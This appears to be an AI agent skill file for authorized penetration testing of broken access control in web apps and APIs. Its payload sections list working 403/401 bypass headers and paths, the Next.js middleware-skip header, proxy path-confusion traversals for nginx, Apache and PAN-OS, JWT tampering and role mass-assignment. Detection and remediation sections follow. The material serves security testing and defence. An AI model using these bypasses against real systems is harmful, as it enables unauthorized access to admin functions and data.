---
name: godmode-access-control
description: "Broken access control for authorized web and API testing (OWASP A01): vertical and horizontal privilege escalation, forced browsing, missing function-level authorization, and client-side-only controls. Covers method and header override bypasses (X-Original-URL, X-Forwarded-For), proxy/app and framework-middleware path-normalization desync (Next.js x-middleware-subrequest, Astro, Nuxt, Fastify, Spring, Apache Confusion, PAN-OS, Traefik/Caddy/nginx), forward-auth header-trust bypasses, role-flag trust, flow/state bypasses, and state-based verification of unauthorized writes. Companion arsenal.md and bypasses.md. Complements godmode-idor (object-level). Load when testing authorization boundaries, admin panels, role separation, 403/401 bypass, or multi-tenant function access."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / API"
severity: high
difficulty: intermediate
triggers:
  - "broken access control"
  - "privilege escalation"
  - "forced browsing"
  - "missing function level authorization"
  - "admin panel bypass"
  - "authorization bypass"
  - "vertical privilege escalation"
  - "role bypass"
  - "owasp a01"
  - "403 bypass"
  - "middleware bypass"
  - "x-middleware-subrequest"
  - "path normalization bypass"
  - "forward auth bypass"
tags:
  - access-control
  - authorization
  - privilege-escalation
  - web
  - owasp-top-10
mitre:
  - T1190
  - T1068
cwe:
  - CWE-284
  - CWE-285
  - CWE-862
  - CWE-863
  - CWE-425
  - CWE-436
  - CWE-647
  - CWE-288
owasp:
  - "A01:2021"
  - "A01:2025"
  - "API5:2023"
  - "WSTG-ATHZ-02"
  - "WSTG-ATHZ-03"
capec:
  - CAPEC-122
tools:
  - burp-suite
  - autorize
  - authmatrix
  - ffuf
  - feroxbuster
  - nomore403
  - auth-analyzer
  - nuclei
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-idor
  - godmode-sqli
  - godmode-prototype-pollution
  - godmode-api-security
  - godmode-nextjs-rsc
  - godmode-edge-misconfiguration
  - godmode-cspt
  - godmode-business-logic
authorization: required
sources:
  - title: "OWASP Top 10 — A01:2021 Broken Access Control"
    url: "https://owasp.org/Top10/A01_2021-Broken_Access_Control/"
    kind: standard
  - title: "OWASP Top 10 (2025) — A01:2025 Broken Access Control"
    url: "https://owasp.org/Top10/2025/A01_2025-Broken_Access_Control/"
    date: "2025"
    kind: standard
  - title: "PortSwigger Web Security Academy — Access control vulnerabilities"
    url: "https://portswigger.net/web-security/access-control"
    kind: docs
  - title: "OWASP WSTG — Testing for Bypassing Authorization Schema (WSTG-ATHZ-02)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/05-Authorization_Testing/02-Testing_for_Bypassing_Authorization_Schema"
    kind: standard
  - title: "OWASP Cheat Sheet — Authorization"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html"
    kind: standard
  - title: "PortSwigger — Autorize / authorization testing"
    url: "https://github.com/PortSwigger/autorize"
    kind: tool
  - title: "PayloadsAllTheThings — Mass Assignment"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Mass%20Assignment"
    kind: research
  - title: "HackTricks — 403 & 401 bypasses"
    url: "https://hacktricks.wiki/en/pentesting-web/403-and-401-bypasses.html"
    kind: research
  - title: "Traefik security advisory GHSA-gm3x-23wp-hc2c (CVE-2025-66490) — path-normalization matcher bypass"
    url: "https://github.com/traefik/traefik/security/advisories/GHSA-gm3x-23wp-hc2c"
    date: "2025-12-09"
    kind: advisory
  - title: "Caddy GHSA-4xrr-hq4w-6vf4 (CVE-2026-27585) — file matcher ignores backslash, bypasses front-proxy path block"
    url: "https://github.com/advisories/GHSA-4xrr-hq4w-6vf4"
    date: "2026-02-24"
    kind: advisory
  - title: "Praetorian — OAuth2-Proxy header-smuggling auth bypass in front of underscore-sensitive apps (CVE-2025-64484)"
    url: "https://www.praetorian.com/advisories/oauth2-proxy-header-normalization-bypass/"
    date: "2026-04-29"
    kind: advisory
  - title: "Joshua Rogers — nginx proxy_pass URL decoding/normalization is dangerous"
    url: "https://joshua.hu/proxy-pass-nginx-decoding-normalizing-url-path-dangerous"
    date: "2025-02-15"
    kind: research
  - title: "Orange Tsai — Breaking Parser Logic (Black Hat USA 2018; nginx alias off-by-slash)"
    url: "https://i.blackhat.com/us-18/Wed-August-8/us-18-Orange-Tsai-Breaking-Parser-Logic-Take-Your-Path-Normalization-Off-And-Pop-0days-Out-2.pdf"
    date: "2018-08-08"
    kind: talk
  - title: "Orange Tsai — Confusion Attacks: exploiting hidden semantic ambiguity in Apache HTTP Server"
    url: "https://devco.re/blog/2024/08/09/confusion-attacks-exploiting-hidden-semantic-ambiguity-in-apache-http-server-en/"
    date: "2024-08-09"
    kind: research
  - title: "Searchlight Cyber (Adam Kues) — Nginx/Apache path confusion to auth bypass in PAN-OS (CVE-2025-0108)"
    url: "https://slcyber.io/blog/nginx-apache-path-confusion-to-auth-bypass-in-pan-os"
    date: "2025-02-12"
    kind: research
  - title: "Vercel — Firewall protects against middleware bypass (CVE-2025-29927, GHSA-f82v-jwr5-mffw)"
    url: "https://vercel.com/changelog/vercel-firewall-proactively-protects-against-vulnerability-with-middleware"
    date: "2025-03-22"
    kind: advisory
  - title: "ProjectDiscovery — Next.js middleware authorization bypass (CVE-2025-29927) header values"
    url: "https://projectdiscovery.io/blog/nextjs-middleware-authorization-bypass"
    date: "2025-03-23"
    kind: research
  - title: "BACScan: Automatic Black-Box Detection of Broken-Access-Control Vulnerabilities in Web Applications (ACM CCS 2025)"
    url: "https://yuanxzhang.github.io/paper/bacscan-ccs25.pdf"
    date: "2025-10"
    kind: research
  - title: "Varonis (Neta Armon) — Count(er) Strike: data inference in ServiceNow (CVE-2025-3648)"
    url: "https://www.varonis.com/blog/counter-strike-servicenow"
    date: "2025-07-18"
    kind: research
  - title: "nomore403 — 40X bypass automation (verb/header/path/encoding)"
    url: "https://github.com/devploit/nomore403"
    kind: tool
---

# Broken Access Control — Offensive Testing Methodology

Access control decides *who can do what*. When it's enforced in the UI but not the server, scoped by role but not by resource, or checked on one route but not its siblings, an authenticated user reaches functions and data they shouldn't. OWASP ranks Broken Access Control the #1 web risk (A01) — in their data essentially every tested app had some form of it. This skill covers the **function/role/path** slice (vertical and horizontal escalation, forced browsing, missing function-level auth, 403/401 bypasses); the **object-level** slice (per-record ownership) lives in `godmode-idor`. In practice you test them together.

> **Authorization:** You will attempt to reach admin functions and other roles' capabilities — stay strictly in scope, use program-provided accounts, perform the minimum action that proves the gap, and avoid state-changing admin operations on production without explicit approval. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Build a role/endpoint matrix** — enumerate every function per role (anon, user, support, admin) by crawling each account separately.
2. **Diff the roles** — anything a high role can do that a low role shouldn't is a candidate; replay high-role requests with low-role sessions.
3. **Forced-browse** the gaps — hit admin/hidden endpoints directly as a low/anon user; the UI hiding them is not a control.
4. **Bypass guards** — method/header/path/role-flag tricks against any 403/401, then the framework-specific middleware variants for the detected stack (see *Framework middleware / router bypass*).
5. **Escalate** — flip role flags, tamper JWT/role claims, abuse registration/password-reset/approval flows.
6. **Verify the effect, not the response** — confirm a write on the object's detail/status page or from a second observer session; many apps return the same 200/302 whether or not the action ran.
7. **Prove safely** with a read-only or reversible action, screenshot role vs access, write up.

---

## Reconnaissance & Surface Mapping — Build the Matrix

```text
# For each role, capture the full set of reachable functions:
anon   -> public pages, login, register, password reset, API docs
user   -> their dashboard, settings, actions
support-> partial admin
admin  -> user management, config, impersonation, export, audit
# Sources of hidden endpoints:
- JS bundles / source maps (admin routes, feature flags, API paths)
- robots.txt, sitemap, swagger/openapi, GraphQL introspection
- old API versions (/v1 vs /v2), mobile endpoints, internal hostnames
- directory/endpoint fuzzing: ffuf/feroxbuster on /admin, /internal, /api/*
- parameter names hinting at roles: role=, is_admin=, debug=, impersonate=
```

Crawl the app **once per account** and save each session's sitemap — the diff between a high-role and low-role crawl is your attack list. Autorize automates the replay; the matrix tells you what to look for.

---

## Detection & Triage

```text
Take a high-privilege request, replay with a lower-privilege (or no) session →
  ├─ 2xx/3xx                            → check the STATE (canary value on the detail/status page,
  │                                        or an observer session); only a verified effect = CONFIRMED
  ├─ same 302/200 for allowed and denied → the response is no oracle; use the state oracle only
  ├─ 200 + partial (read works, write 403) → function-level gap on read only; note scope
  ├─ 302 to login / 401                 → auth required (try forced browse variants / token tamper)
  ├─ 403                                 → authz present → run the 403-bypass tree below
  └─ 404                                 → may be "authz-denied" in disguise → vary method/path/version
```

### Role/permission matrix with Autorize & AuthMatrix

```text
# Autorize: set the LOW-priv (or unauthenticated) token as the test identity; browse as a HIGH-priv
#   user; review every request flagged "Bypassed!" — those are endpoints the low role reached.
# AuthMatrix: define roles (columns) x requests (rows), run once, get a full allow/deny grid.
#   Best when there are >2 roles — it surfaces exactly which role reaches which function.
# Auth Analyzer (Burp): many sessions at once, auto-replaces session cookies/CSRF tokens per session.
```

Response-based oracles miss real bugs and report false ones: BACScan (ACM CCS 2025) cites an app whose order deletion returns 302 whether or not it succeeded, and reports the Burp+Autorize baseline at 54% recall on modification-type BAC. DELETE operations made up 48.89% of its modification findings, because many apps bind insert/update to the session user but delete by raw id. Plant a canary value, find the page that shows it, replay the write as the attacker, then re-read that page.

---

## Exploitation

### Vertical privilege escalation (reach higher-role functions)

```http
# Forced browsing: low/anon user hits an admin function directly
GET /admin/users HTTP/1.1                 Cookie: session=<low-priv>
POST /admin/users/1024/promote HTTP/1.1   Cookie: session=<low-priv>
# Role parameter trust (server believes a client-supplied role)
POST /api/users {"email":"x","role":"admin"}
PATCH /api/users/self {"isAdmin":true}
# Registration/approval flow gaps — self-register then self-approve, or skip an approval step
```

### Horizontal + cross-role function access

```text
# Same-level users reaching each other's functions, or a "support" role using admin-only actions.
# Combine with godmode-idor: function reachable AND object not owned = full compromise.
```

### 403 / 401 bypass tree

```text
# HTTP method
GET /admin -> 403  ->  POST /admin   PUT /admin   PATCH   HEAD   OPTIONS   TRACE   arbitrary verb
# Method-override headers (gateway honors them)
X-HTTP-Method-Override: GET     X-Method-Override: GET     X-HTTP-Method: GET
# URL/path normalization & traversal-to-bypass (front-end allows, back-end routes differently)
/admin   ->  /Admin  /ADMIN  /admin/  /admin/.  /admin/..;/admin  /%2e/admin  /admin%20  /admin..;/
/admin   ->  /./admin   /admin//   /admin%2f   /admin#   /admin?   /;/admin   /admin.json
# Source/forwarding header trust (app thinks request is internal/from localhost/admin host)
X-Original-URL: /admin      X-Rewrite-URL: /admin
X-Forwarded-For: 127.0.0.1  X-Forwarded-Host: internal  X-Real-IP: 127.0.0.1
X-Custom-IP-Authorization: 127.0.0.1    Client-IP: 127.0.0.1    Host: localhost
# Referer-based "admin" checks
Referer: https://target/admin
# Path confusion between proxy and app (classic access-control break)
/public/..%2fadmin     /static/..;/admin     double-encoding %252e%252e
```

The mechanism: the component enforcing authz and the component routing the request disagree about what the path/method/source *is*. Walk the tree and watch for any 200 or behavior change.

### Framework middleware / router bypass

When authorization lives only in edge/framework middleware, the middleware and the router can match different strings. Fingerprint the stack, then replay each protected path with no or a low-priv session using that framework's variants and compare with the canonical path's 302/401/403.

| Stack tell | Variant to send | Source (verified in cvelistV5) |
|---|---|---|
| Next.js (`/_next/static/`, `x-middleware-rewrite`/`x-middleware-next` on protected routes) | `x-middleware-subrequest: middleware` / `src/middleware` (12.2+), `middleware:middleware:middleware:middleware:middleware` (13.2.0+), `pages/_middleware` (<12.2) | CVE-2025-29927 (11.1.4 to <12.3.5, 13.x <13.5.9, 14.x <14.2.25, 15.x <15.2.3; GHSA-f82v-jwr5-mffw) |
| Next.js App Router | `/dashboard.rsc` with `RSC: 1`; segment-prefetch URLs | CVE-2026-44575 (15.2.0 to <15.5.16, 16.x <16.2.5) |
| Next.js Pages Router + i18n | locale-less `/_next/data/<buildId>/<page>.json` | CVE-2026-44573 (12.2.0 to <15.5.16, 16.x <16.2.5) |
| Next.js, root-level pages | pathname-based middleware skipped for `/foo` (not `/` or `/foo/bar`) | CVE-2024-51479 (<14.2.15) |
| Astro | `/%61dmin`, then double-encoded `/%2561dmin` (first fix decoded once) | CVE-2025-64765, CVE-2025-66202 (<5.15.8) |
| Nuxt route rules | `//admin/secret`, `/docs/%2Finternal/guide` | CVE-2026-147610 (3.0.0 to <4.7.0) |
| Fastify `@fastify/middie` path-scoped middleware | `/%61dmin` (CVE-2026-22031, <9.1.0); absolute-form target `GET http://target/admin HTTP/1.1` (CVE-2026-85184, 9.1.0 to <9.3.4) | cvelistV5 records |
| `@hono/node-server` serveStatic under `/admin/*` middleware | encoded slash `%2F` in the path | CVE-2026-29087 (<1.19.10) |
| Spring Boot actuator / static matchers | append a trailing slash: `/actuator/env/` | CVE-2026-59414 (EndpointRequest/PathRequest) |
| Spring WebFlux static resources | non-permitAll rules on static resources bypassable | CVE-2024-38821 |

Every transport form of a route (`.rsc`, `/_next/data`, static handler, island/partial render endpoint) is a separate target. Next.js specifics, RSC and Server Action authorization are covered in `godmode-nextjs-rsc`. A vulnerable framework version is not proof of an exploitable host: show the protected content returned.

### Front tier makes the decision, back tier decodes again

```text
# Apache Confusion (Orange Tsai, 2024-08-09): <Files "admin.php"> + Require valid-user, PHP via mod_proxy/PHP-FPM
GET /admin.php%3Fooo.php            # httpd sees filename "admin.php?ooo.php" (no match), FPM runs admin.php
# PAN-OS CVE-2025-0108 (Searchlight Cyber, 2025-02-12): nginx sets X-pan-AuthCheck: off for ^/unauth/.+$,
# Apache decodes a second time on an internal redirect
GET /unauth/%252e%252e/php/ztp_gate.php/PAN_help/x.css
# nginx proxy_pass WITH a URI forwards the decoded, normalized path (Joshua Rogers, 2025-02-15)
location /1/ { proxy_pass http://127.0.0.1:8080/; }   ->  /1/filename%2F%2E%2E%2F reaches the backend as /
# nginx alias off-by-slash (Orange Tsai, Black Hat USA 2018): location without trailing slash + alias with one
location /static { alias /home/app/static/; }         ->  /static../settings.py reads outside the alias dir
```

Look for path prefixes a front tier exempts (`/unauth/`, `/public/`, `/static/`, `/outpost.*`) and try encoded traversal from inside them. Edge config issues (nginx/Apache/CDN misconfiguration) at large are covered in `godmode-edge-misconfiguration`.

### Role-claim / token tampering (overlap with auth)

```text
# JWT: alg:none, weak HMAC secret (crack with hashcat), kid injection, or editable role claim
{"sub":"user","role":"admin"}  -> re-sign if secret known / downgrade alg -> replay
# Opaque/role cookies: flip role=user -> role=admin, group ids, tenant ids
# GraphQL: call admin-only mutations directly (introspection reveals them); per-field authz often missing
mutation { deleteUser(id:"1002"){ ok } }
```

Deep auth-token work (JWT algorithm confusion, OAuth, SAML) belongs in the dedicated auth skills; here, test whether a *tampered role* actually grants function access.

### Multi-step flow & state bypasses

```text
# Skip a step: go straight to step 3's endpoint without completing step 1-2 (e.g. checkout, KYC, MFA enroll)
# Replay a privileged intermediate token/state to a lower-priv account
# Force-browse the "success"/"confirm" endpoint of a flow you shouldn't finish
# Mass-assignment during an allowed update to set a field a higher role controls (role, balance, verified)
```

### Forced-browsing automation

```bash
# Discover hidden/admin functions, then test each as low-priv
feroxbuster -u https://target -w routes.txt -C 404 -x json
ffuf -u https://target/FUZZ -w admin-wordlist.txt -mc 200,201,204,301,302,403 -H "Cookie: session=<low>"
# 403s are interesting — they exist but block you -> feed into the bypass tree
```

---

## Payload Arsenal

The curated 403/401 and escalation sets below cover the common path; the **exhaustive matrix** (every method/header/path-mutation permutation, per-proxy normalization tricks, role-flag and JWT escalation payloads, and the matching `nomore403`/`ffuf` automation) is in [`arsenal.md`](arsenal.md). Each entry is tied to the control it defeats.

### 403 / 401 bypass — the high-yield subset (apply against any guard)

```http
# method + override
POST /admin        PUT /admin        PATCH /admin        TRACE /admin       <arbitrary> /admin
X-HTTP-Method-Override: GET      X-Method-Override: GET      X-HTTP-Method: GET
# source-trust headers (app thinks the request is internal/localhost/admin-host)
X-Original-URL: /admin           X-Rewrite-URL: /admin
X-Forwarded-For: 127.0.0.1       X-Real-IP: 127.0.0.1       Client-IP: 127.0.0.1
X-Forwarded-Host: localhost      X-Custom-IP-Authorization: 127.0.0.1       Host: localhost
Referer: https://target/admin
# path normalization desync (front-end ACL matches literal, app routes normalized)
/admin/   /admin/.   /admin//   /./admin   /admin%20   /admin%09   /admin?   /admin#
/admin..;/   /admin;/   /%2e/admin   /admin%2f   /ADMIN   /Admin   /admin.json   /admin;.css
/%61dmin   /adm%69n   (encode one letter)   //admin   /./admin/./
# encoded-char matcher bypass (Traefik CVE-2025-66490 class: %2f %5c %00 %3b %3f %23)
/admin%2F   /prefix%2f..%2fadmin   /app%23/admin   /app%3f/admin
# glob-escape backslash upstream (Caddy CVE-2026-27585: nginx blocks /secret, Caddy file matcher ignores \)
/secre%5ct/secret.txt
# framework / front-tier variants (see Framework middleware section)
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
GET http://target/admin HTTP/1.1      //admin/secret      /admin.php%3Fooo.php
# forward-auth header trust
X-Forwarded-For: a        X_Forwarded_Email: admin@target        Connection: close, X-Forwarded-Host
# double / overlong encoding
/%252e%252e/admin      /%c0%af admin
```

### Role-flag / mass-assignment escalation

```text
POST /api/users              {"email":"x","role":"admin"}        {"roles":["admin"]}
PATCH /api/users/self        {"isAdmin":true}  {"is_staff":true}  {"admin":1}  {"verified":true}
hidden fields to try: role roles isAdmin is_admin is_staff group groupId permissions
                      tenantId orgId accountType plan verified approved balance credit
```

### Token / claim tamper (test whether a *tampered role* grants function access)

```text
JWT: alg:none ; {"role":"admin"} re-signed with cracked HMAC ; kid/jku/x5u injection
Opaque cookie: role=user->admin ; group/tenant id swap ; base64 role blob flip
GraphQL: call admin-only mutations directly (introspection lists them)
```

---

## Current Techniques & Recent CVEs

Broken access control is mostly per-app logic, but 2025–2026 brought a wave of **reverse-proxy ↔ application path-normalization** CVEs — the enforcing tier and the routing tier disagree about the path. Verify any CVE/version against the vendor advisory before citing.

| Date | Technique / fact | Applies to | Notes / Source |
|---|---|---|---|
| 2021 / 2025 | **A01 is #1 in both editions** — 2025: 100% of tested apps had some form of BAC, 40 CWEs mapped, SSRF (CWE-918) now listed under A01 | all web/APIs | OWASP Top 10 A01:2021 and A01:2025 |
| 2025-03 | **Next.js middleware skip (CVE-2025-29927)** — `x-middleware-subrequest` makes middleware treat the request as internal and skip auth | Next.js 11.1.4 to <12.3.5, 13 <13.5.9, 14 <14.2.25, 15 <15.2.3 | Vercel / GHSA-f82v-jwr5-mffw; ProjectDiscovery header values |
| 2025-2026 | **Framework middleware vs router mismatches** — Next.js `.rsc`/`_next/data` variants (CVE-2026-44575/44573), Astro decode mismatch (CVE-2025-64765/66202), Nuxt `//` and `%2F` (CVE-2026-147610), Fastify middie encoded/absolute-form (CVE-2026-22031/85184), Hono `%2F` (CVE-2026-29087), Spring Boot trailing slash (CVE-2026-59414) | framework apps doing authz in middleware | cvelistV5 records; see Framework middleware section |
| 2024-08 | **Apache Confusion Attacks** — `%3F` truncation, DocumentRoot and handler confusion (CVE-2024-38474/38475, httpd ≤2.4.59) | Apache httpd + mod_rewrite/mod_proxy | Orange Tsai, Black Hat USA 2024 |
| 2025-02 | **PAN-OS CVE-2025-0108** — nginx sets `X-pan-AuthCheck: off` for `/unauth/`, Apache double-decodes `%252e%252e` | PAN-OS management UI | Searchlight Cyber (Adam Kues) |
| 2025-12 | **Traefik path-normalization matcher bypass (CVE-2025-66490)** — URL-encoded restricted chars (`%2f %5c %00 %3b %3f %23`) skip the middleware chain on `Path`/`PathPrefix`/`PathRegex` routes, e.g. `/admin%2F` | Traefik v2 <2.11.32, v3 <3.6.3 (per the CVE record's affected ranges; its prose version string is garbled) | GHSA-gm3x-23wp-hc2c |
| 2026-02 | **Caddy file-matcher backslash (CVE-2026-27585)** — Caddy's `try_files` glob ignores an escaped normal char, so `/secre%5ct/secret.txt` dodges a front nginx `location /secret { return 403; }` and Caddy serves `secret/` | Caddy <2.11.1 behind a path-blocking proxy | GHSA-4xrr-hq4w-6vf4 |
| 2025-02 | **nginx `proxy_pass` with a URI** forwards the decoded, normalized path (`/1/x%2F%2E%2E%2F` → backend `/`) | nginx reverse proxies | Joshua Rogers; fix: `proxy_pass` without URI or `rewrite ^ $request_uri;` |
| 2018 | **nginx `alias` off-by-slash** — `location /static` (no trailing slash) + `alias /home/app/static/` → `/static../settings.py` | nginx static configs | Orange Tsai, Black Hat USA 2018 |
| 2024-2025 | **Hop-by-hop header stripping** — client lists proxy-added headers in `Connection:` so the proxy deletes them (Fabio CVE-2025-48865, Traefik CVE-2024-45410, Apache CVE-2022-31813) | apps trusting `X-Forwarded-*` | Praetorian |
| 2025-11 | **Underscore header smuggling** — `X_Forwarded_Email` passes OAuth2-Proxy's filter; WSGI/PHP backends turn `_` into `-` (CVE-2025-64484, <7.13.0) | OAuth2-Proxy before Django/Flask/FastAPI/PHP | Praetorian advisory |
| 2024-2026 | **Forward-auth fail-open** — authentik: unparsable `X-Forwarded-For: a` skipped password login (CVE-2024-47070); `/outpost.goauthentik.io` + encoded traversal (CVE-2026-160086). Tinyauth trusted client `X-Original-URL` (CVE-2026-137182) | IdP/auth-proxy setups | cvelistV5 records |
| 2025-07 | **Count oracle in denied responses** — ServiceNow conditional ACLs leaked data through range queries / row counts (CVE-2025-3648) | SaaS list views | Varonis "Count(er) Strike" |
| ongoing | **403/401 bypass via path & header confusion** — `X-Original-URL`, `X-Forwarded-For: 127.0.0.1`, `/..;/`, normalization gaps between proxy and app | apps behind reverse proxies/API gateways | PortSwigger / HackTricks 403-bypass |
| ongoing | **Missing function-level auth** — admin mutations/endpoints reachable by direct request; UI-only hiding | REST/GraphQL | OWASP; GraphQL introspection reveals admin ops |
| ongoing | **Role-flag / mass-assignment escalation** — `role=admin`/`isAdmin=true` accepted on create/update | apps trusting client role fields | pair with `godmode-idor` mass-assignment |
| ongoing | **Flow/state skipping** — jumping past approval/MFA/payment steps by calling later endpoints directly | multi-step business flows | business-logic testing |

---

## WAF / Filter / Defense Bypass

```text
# The access-control bypass set IS largely the 403/401 tree — apply it whenever a guard fires:
- method swap + method-override headers
- path normalization: case, trailing /, /./, /..;/, %2e, %2f, double-encoding, ;params, .json/.;
- source-trust headers: X-Forwarded-For/Host, X-Original-URL, X-Rewrite-URL, Client-IP, Host: localhost
- protocol/version: HTTP/1.0 vs 2, /v1 vs /v2, http vs https vhost
- content-type flip (json<->form<->xml) if authz keys off one parser
```

Always vary one dimension at a time so you learn which inconsistency the bypass exploits — that detail is the remediation. The **full bypass playbook** — the complete 403/401 permutation matrix, per-proxy normalization CVE payloads (Traefik/Caddy/nginx encoded-separator tricks), flow-state and token-tamper escalation, and `nomore403`/`ffuf` automation — is in [`bypasses.md`](bypasses.md).

---

## Proving Impact (Safe PoC)

- **Read gap:** retrieve an admin-only page/record as a low/anon user; screenshot the response alongside the role you used. Prefer non-sensitive admin views (a settings label, a count) over dumping user data.
- **Write/privileged action:** demonstrate with the smallest reversible action (promote a *test* account you control, toggle a benign setting) and revert it; do not perform destructive or customer-affecting admin operations. Where production write is risky, prove reachability with a dry-run/validation response (e.g. a 200/precondition on the admin endpoint) and state the impact.
- **Escalation:** show the before/after role (e.g. `role:user` → function succeeds that requires `admin`). Screenshot the tampered request and the privileged result.
- Capture the exact request and the role/session used so the authorization gap is reproducible and the fix is obvious.

## Detection / Defender View

- **Framework/proxy tells:** `x-middleware-subrequest` from outside; `RSC: 1` or `.rsc` on protected paths from unauthenticated sessions; locale-less `/_next/data/`; absolute-form request targets; leading `//`; `%3F`, `%252e`, `%5c` in paths; non-IP `X-Forwarded-For`; underscore-named identity headers; `Connection:` listing `X-Forwarded-*`.
- **In logs:** low-privilege sessions requesting admin/internal paths; 403/404 bursts followed by a 200 (bypass success); requests carrying `X-Original-URL`/`X-Rewrite-URL`/`X-Forwarded-For: 127.0.0.1`/method-override headers; unusual HTTP methods on sensitive routes; role fields in create/update bodies; direct hits to multi-step endpoints out of order.
- **Signatures/queries:** alert when a request's authenticated role ≠ the route's required role; detect path-normalization anomalies at the app layer (not just the proxy); flag JWTs with `alg:none` or role changes; monitor admin endpoints for non-admin principals.
- **Hunt:** accounts touching functions above their role; forced-browsing patterns (sequential admin-path probing); privilege changes not initiated by an admin; proxy/app routing mismatches (same path, different outcome).

## Remediation

- **Deny by default**; grant access explicitly per function and per record. Enforce every check **server-side** — the UI/client is never a control.
- **Centralise authorization** (middleware/policy engine, e.g. RBAC/ABAC) invoked on every route and mutation; don't scatter ad-hoc `if role==` checks that drift.
- **Never trust client-supplied role/identity** (role fields, headers, cookies); derive the principal from the authenticated session/token and the required permission from the server-side route config.
- **Normalise then authorize**: canonicalise the path/method before the access check so the enforcing layer and the routing layer agree (kills `/..;/`, case, encoding bypasses); ignore `X-Original-URL`/override headers unless explicitly trusted.
- **Authorize at the route handler or data layer, not only in edge middleware** (Next.js, Fastify and Nuxt advisories all point there); strip `x-middleware-subrequest` at the edge; in nginx, set or clear `X-Original-URL`/`X-Original-URI` before `auth_request`, prefer `proxy_pass` without a URI, and keep underscore headers dropped (nginx default `underscores_in_headers off`).
- **Apply the same checks everywhere**: all API versions, content types, methods, and GraphQL fields/mutations; disable introspection in prod or authorize it.
- **Guard flows and mass assignment**: enforce step order and re-check state server-side; allow-list writable fields; re-verify role on privileged mutations.
- **Log and alert** on access-control denials and anomalies; test authorization in CI with role-matrix tests.

## Engagement Cheatsheet

```bash
# 1. crawl per role (anon/user/support/admin); save each sitemap
# 2. diff roles -> list of high-role functions; replay them with low/anon sessions (Autorize/AuthMatrix)
# 3. forced-browse hidden/admin routes (feroxbuster/ffuf) as low-priv; 403s -> bypass tree
# 4. 403 bypass: method swap, X-Original-URL / X-Forwarded-For:127.0.0.1, /..;/ , %2e, trailing /, .json
# 5. role tamper: role=admin / isAdmin=true on create/update; JWT role claim; call admin GraphQL mutations
# 6. flow skip: hit later-step endpoints directly; mass-assign privileged fields
# 7. prove with read/reversible action, screenshot role vs access, write up with the exact gap
```

## Pitfalls & OPSEC

- **404 can mean "denied."** Don't conclude an endpoint is safe from a single 404 — vary method, path shape, and version first.
- **403 bypasses are inconsistency bugs** — a trick that works on one route may not on another; test per-endpoint and record which inconsistency applied.
- **Admin actions are dangerous** — promoting/deleting/exporting affects real users; use test accounts, reversible actions, and get approval for production writes.
- **Framework version ≠ exploitable host** — a vulnerable Next.js/Nuxt version only matters if authz sits in middleware on that route; prove it with returned protected content.
- **Separate the slices** — a reachable admin *function* on an object you don't own needs `godmode-idor` too; don't conflate function-level and object-level findings.
- **Client-side "role" rendering fools you** — the menu hiding a button is not access control; always test the server endpoint directly.
- **Noise** — forced browsing and 403 fuzzing generate many requests and alerts; throttle, scope wordlists, and prefer targeted replay from the role matrix.
- **Token tampering scope** — cracking/forging tokens may exceed a bug-bounty's rules; confirm it's permitted before attacking the signing key.

## Key References

- CWE-284 (Improper Access Control), CWE-285, CWE-862 (Missing Authorization), CWE-863, CWE-425 (Forced Browsing); OWASP A01:2021 & A01:2025; WSTG-ATHZ-02; CAPEC-122; ATT&CK T1190, T1068, T1548.
- OWASP Top 10 — A01 Broken Access Control (2021 & 2025) — https://owasp.org/Top10/A01_2021-Broken_Access_Control/ , https://owasp.org/Top10/2025/A01_2025-Broken_Access_Control/
- PortSwigger Web Security Academy — Access control vulnerabilities — https://portswigger.net/web-security/access-control
- OWASP WSTG — Bypassing Authorization Schema (ATHZ-02) — https://owasp.org/www-project-web-security-testing-guide/ ; OWASP Authorization Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html
- Autorize — https://github.com/PortSwigger/autorize ; nomore403 — https://github.com/devploit/nomore403 ; PayloadsAllTheThings Mass Assignment — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Mass%20Assignment ; HackTricks — 403/401 bypasses — https://hacktricks.wiki/en/pentesting-web/403-and-401-bypasses.html
- Orange Tsai — Breaking Parser Logic (BH USA 2018) — https://i.blackhat.com/us-18/Wed-August-8/us-18-Orange-Tsai-Breaking-Parser-Logic-Take-Your-Path-Normalization-Off-And-Pop-0days-Out-2.pdf ; Confusion Attacks (2024-08-09) — https://devco.re/blog/2024/08/09/confusion-attacks-exploiting-hidden-semantic-ambiguity-in-apache-http-server-en/
- Searchlight Cyber — PAN-OS CVE-2025-0108 — https://slcyber.io/blog/nginx-apache-path-confusion-to-auth-bypass-in-pan-os ; Joshua Rogers — nginx proxy_pass — https://joshua.hu/proxy-pass-nginx-decoding-normalizing-url-path-dangerous
- Next.js CVE-2025-29927 — https://vercel.com/changelog/vercel-firewall-proactively-protects-against-vulnerability-with-middleware ; https://projectdiscovery.io/blog/nextjs-middleware-authorization-bypass
- Traefik GHSA-gm3x-23wp-hc2c — https://github.com/traefik/traefik/security/advisories/GHSA-gm3x-23wp-hc2c ; Caddy GHSA-4xrr-hq4w-6vf4 — https://github.com/advisories/GHSA-4xrr-hq4w-6vf4 ; Praetorian OAuth2-Proxy — https://www.praetorian.com/advisories/oauth2-proxy-header-normalization-bypass/
- BACScan (ACM CCS 2025) — https://yuanxzhang.github.io/paper/bacscan-ccs25.pdf ; Varonis ServiceNow count inference — https://www.varonis.com/blog/counter-strike-servicenow
